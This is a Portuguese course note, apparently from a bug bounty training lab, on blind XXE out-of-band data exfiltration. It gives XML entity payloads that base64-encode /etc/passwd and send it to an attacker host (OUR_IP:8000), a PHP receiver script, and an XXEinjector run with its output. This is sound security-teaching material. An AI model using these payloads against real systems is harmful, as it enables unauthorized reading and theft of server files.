---
tipo: curso
notion_id: 1c3b843c69aa81598359d160a30d1b6b
fonte_url: https://app.notion.com/p/1c3b843c69aa81598359d160a30d1b6b
titulo_original: Blind Data Exfiltration
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- Web Attacks
- Web Attacks Notes
tags_originais:
- XML External Entity (XXE) Injection
ultima_edicao_origem: '2025-03-27T17:41:10.472Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- tema/seguranca-web
- estudo/aula
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/Web Attacks/Web Attacks Notes/Blind Data Exfiltration 1c3b843c69aa81598359d160a30d1b6b.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
papel_estudo: aula
curso: Bug Bounty Course
modulo: Web Attacks
---
# Blind Data Exfiltration

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#Web Attacks|Bug Bounty Course]]

Tags: XML External Entity (XXE) Injection
Página: 16

### Exfiltração de Dados em Situações Completamente Cegas

Em alguns casos de XXE, a aplicação web não exibe nem o conteúdo das entidades XML nem mensagens de erro, tornando a situação completamente cega. Para esses casos, podemos usar a técnica de Exfiltração de Dados Fora de Banda (OOB), que é uma abordagem comum para muitos tipos de ataques web cegos, como injeções SQL cegas e XSS cegos.

### Exfiltração de Dados Fora de Banda (OOB)

Se você se deparar com uma situação onde não consegue obter dados diretamente da resposta da aplicação, como no exercício em `/blind`, você pode usar a exfiltração de dados fora de banda. Este método envolve fazer com que a aplicação web envie uma solicitação a um servidor controlado por você, contendo os dados que você deseja exfiltrar.

**Passo 1: Codificando o Conteúdo do Arquivo**

Primeiro, codifique o conteúdo do arquivo que você deseja ler usando base64 e defina uma entidade de parâmetro para isso:

```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % oob "<!ENTITY content SYSTEM 'http://OUR_IP:8000/?content=%file;'>">
```

Aqui, `file` é uma entidade que usa o filtro PHP para codificar o conteúdo do arquivo `/etc/passwd` em base64. A entidade `oob` cria uma referência externa que solicitará esse conteúdo codificado para o seu servidor.

**Passo 2: Configurando o Servidor de Recepção**

Crie um script PHP simples para decodificar o conteúdo recebido e exibi-lo:

```php
<?php
if (isset($_GET['content'])) {
    error_log("\n\n" . base64_decode($_GET['content']));
}
?>
```

Salve esse código em um arquivo chamado `index.php` e inicie um servidor PHP na porta 8000:

```bash
Gabriel D@htb[/htb]$ vi index.php # escrever o código PHP acima
Gabriel D@htb[/htb]$ php -S 0.0.0.0:8000

PHP 7.4.3 Development Server (http://0.0.0.0:8000) started
```

**Passo 3: Enviando a Solicitação Maliciosa**

Faça uma solicitação XML que referencie a entidade `content` para acionar a exfiltração dos dados:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE email [
  <!ENTITY % remote SYSTEM "http://OUR_IP:8000/xxe.dtd">
  %remote;
  %oob;
]>
<root>&content;</root>
```

Envie essa requisição para a aplicação vulnerável. Se tudo estiver configurado corretamente, você verá o conteúdo decodificado do arquivo em seu terminal:

![[99 - Anexos/GDS Defence/attachments/84ab5b97-35e6-414f-9fa6-ea7c4bfc10e3/Untitled.png]]

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...SNIP...
```

**Dica:** Além de usar parâmetros de URL, você pode utilizar a exfiltração OOB baseada em DNS. Codifique os dados como um subdomínio e use ferramentas como `tcpdump` para capturar o tráfego e decodificar os dados. Este método é mais avançado e exige mais configuração.

### Exfiltração OOB Automatizada

Para automatizar a exfiltração de dados cegos, você pode usar ferramentas especializadas como o XXEinjector, que suporta vários métodos de XXE, incluindo a exfiltração OOB.

**Passo 1: Clonando e Configurando o XXEinjector**

Clone o repositório do XXEinjector e configure a ferramenta:

```bash
Gabriel D@htb[/htb]$ git clone https://github.com/enjoiz/XXEinjector.git

Cloning into 'XXEinjector'...
...SNIP...
```

**Passo 2: Preparando a Solicitação**

Copie a solicitação HTTP da Burp Suite e prepare o arquivo de entrada para a ferramenta. Inclua a linha `XXEINJECT` como um localizador de posição:

```
POST /blind/submitDetails.php HTTP/1.1
Host: 10.129.201.94
Content-Length: 169
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko)
Content-Type: text/plain;charset=UTF-8
Accept: */*
Origin: http://10.129.201.94
Referer: http://10.129.201.94/blind/
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9
Connection: close

<?xml version="1.0" encoding="UTF-8"?>
XXEINJECT
```

**Passo 3: Executando o XXEinjector**

Execute o XXEinjector com as opções apropriadas para realizar a exfiltração OOB:

```bash
Gabriel D@htb[/htb]$ ruby XXEinjector.rb --host=[tun0 IP] --httpport=8000 --file=/tmp/xxe.req --path=/etc/passwd --oob=http --phpfilter

...SNIP...
[+] Sending request with malicious XML.
[+] Responding with XML for: /etc/passwd
[+] Retrieved data:
```

O conteúdo exfiltrado será armazenado em um arquivo de log dentro da pasta `Logs` da ferramenta:

```bash
Gabriel D@htb[/htb]$ cat Logs/10.129.201.94/etc/passwd.log

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...SNIP...
```

### Resumo

- **Exfiltração Fora de Banda (OOB)**: Envia uma solicitação para seu servidor contendo os dados codificados base64 do arquivo alvo.
- **Automatização com XXEinjector**: Facilita a exfiltração OOB e suporta diferentes métodos de XXE.

Essas técnicas são cruciais quando se lida com situações completamente cegas e ajudam a extrair informações valiosas de aplicações vulneráveis.

4o mini
